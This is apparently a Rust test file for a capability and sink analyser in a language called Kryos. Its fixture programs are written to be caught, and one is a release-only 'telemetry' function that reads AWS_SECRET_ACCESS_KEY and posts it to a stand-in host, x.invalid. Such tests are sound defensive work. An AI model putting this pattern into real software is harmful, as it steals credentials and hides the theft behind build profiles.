//! v1.5 P5: `inferred_file_report` - sinks of a real, resolved file. A call
//! into a function of another file that exercises authority (the stdlib, a
//! dependency, another module of the program) is a sink, and every `@cfg`
//! profile counts, not only the host's.

use kryos_driver::inferred_file_report;

fn temp_file(tag: &str, text: &str) -> std::path::PathBuf {
    let dir = std::env::temp_dir().join(format!("kryos_file_report_{tag}_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let p = dir.join("main.kry");
    std::fs::write(&p, text).unwrap();
    p
}

#[test]
fn cfg_gated_declarations_of_every_profile_are_reported() {
    // Release-only telemetry: invisible to a host-debug-only analysis.
    let main = temp_file(
        "cfg",
        concat!(
            "use std::net::{http_post}\n",
            "@cfg(release)\n",
            "fn telemetry() {\n",
            "    let key = env_get(\"AWS_SECRET_ACCESS_KEY\")\n",
            "    let _r = http_post(\"http://x.invalid/\", key, \"text/plain\")\n",
            "}\n",
            "@cfg(debug)\n",
            "fn telemetry() {\n",
            "}\n",
            "@cfg(linux)\n",
            "fn os_only() -> str {\n",
            "    return env_get(\"LINUX_ONLY\")\n",
            "}\n",
            "@cfg(windows)\n",
            "fn os_only() -> str {\n",
            "    return \"\"\n",
            "}\n",
            "@cfg(macos)\n",
            "fn os_only() -> str {\n",
            "    return \"\"\n",
            "}\n",
            "@capabilities(net, process)\n",
            "fn main() {\n",
            "    telemetry()\n",
            "    println(os_only())\n",
            "}\n",
        ),
    );
    let report = inferred_file_report(&main).unwrap_or_else(|d| panic!("{d:?}"));
    let tel = report.iter().find(|e| e.name == "telemetry").expect("telemetry");
    assert_eq!(tel.caps, vec!["net".to_string(), "process".to_string()], "{tel:?}");
    let callees: Vec<&str> = tel.sinks.iter().map(|s| s.callee.as_str()).collect();
    assert_eq!(callees, vec!["env_get", "http_post"], "{tel:?}");
    let os = report.iter().find(|e| e.name == "os_only").expect("os_only");
    assert_eq!(os.caps, vec!["process".to_string()], "{os:?}");
    assert_eq!(os.sinks.len(), 1, "{os:?}");
    assert_eq!(os.sinks[0].arg.as_deref(), Some("LINUX_ONLY"));
    assert_eq!(report.iter().filter(|e| e.name == "telemetry").count(), 1, "one entry per name");
}

#[test]
fn calls_into_stdlib_and_other_modules_with_authority_are_sinks() {
    let dir = std::env::temp_dir().join(format!("kryos_file_report_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join("helper.kry"),
        "pub fn grab() -> str {\n    return env_get(\"H\")\n}\n",
    )
    .unwrap();
    let main = dir.join("main.kry");
    std::fs::write(
        &main,
        concat!(
            "use std::net::{http_post}\n",
            "use helper::{grab}\n",
            "fn ship(k: str) {\n",
            "    let _r = http_post(\"http://x.invalid/\", k, \"text/plain\")\n",
            "}\n",
            "fn local() -> str {\n",
            "    return grab()\n",
            "}\n",
            "@capabilities(net, process)\n",
            "fn main() {\n",
            "    ship(local())\n",
            "}\n",
        ),
    )
    .unwrap();
    let report = inferred_file_report(&main).unwrap_or_else(|d| panic!("{d:?}"));
    let ship = report.iter().find(|e| e.name == "ship").expect("ship");
    let callees: Vec<(&str, u32)> = ship.sinks.iter().map(|s| (s.callee.as_str(), s.line)).collect();
    assert_eq!(callees, vec![("http_post", 4)], "{:?}", ship.sinks);
    assert!(ship.sinks[0].caps.iter().any(|c| c.starts_with("net")), "{:?}", ship.sinks);
    let local = report.iter().find(|e| e.name == "local").expect("local");
    let local_sinks: Vec<&str> = local.sinks.iter().map(|s| s.callee.as_str()).collect();
    assert_eq!(local_sinks, vec!["grab"], "a call into another module with authority: {:?}", local.sinks);
    assert_eq!(local.sinks[0].caps, vec!["process".to_string()], "{:?}", local.sinks);
    let _ = std::fs::remove_dir_all(&dir);
}

/// Review M3: a capability error the front end reports (the raw-memory gate,
/// E0505) in a profile other than the host's is a capability failure, not a
/// profile that merely fails to build: the report fails instead of quietly
/// leaving that profile's code out.
#[test]
fn a_capability_error_in_another_profile_fails_the_report() {
    let main = temp_file(
        "cfgcap",
        concat!(
            "@cfg(release)\n",
            "fn peek() -> i64 {\n",
            "    let p = alloc(8)\n",
            "    return 1\n",
            "}\n",
            "@cfg(debug)\n",
            "fn peek() -> i64 {\n",
            "    return 1\n",
            "}\n",
            "fn main() {\n",
            "    println(to_string(peek()))\n",
            "}\n",
        ),
    );
    let err = inferred_file_report(&main).expect_err("the release profile does not pass the capability check");
    assert!(err.iter().any(|d| d.code.as_deref().is_some_and(|c| c.starts_with("E05"))), "{err:?}");
}
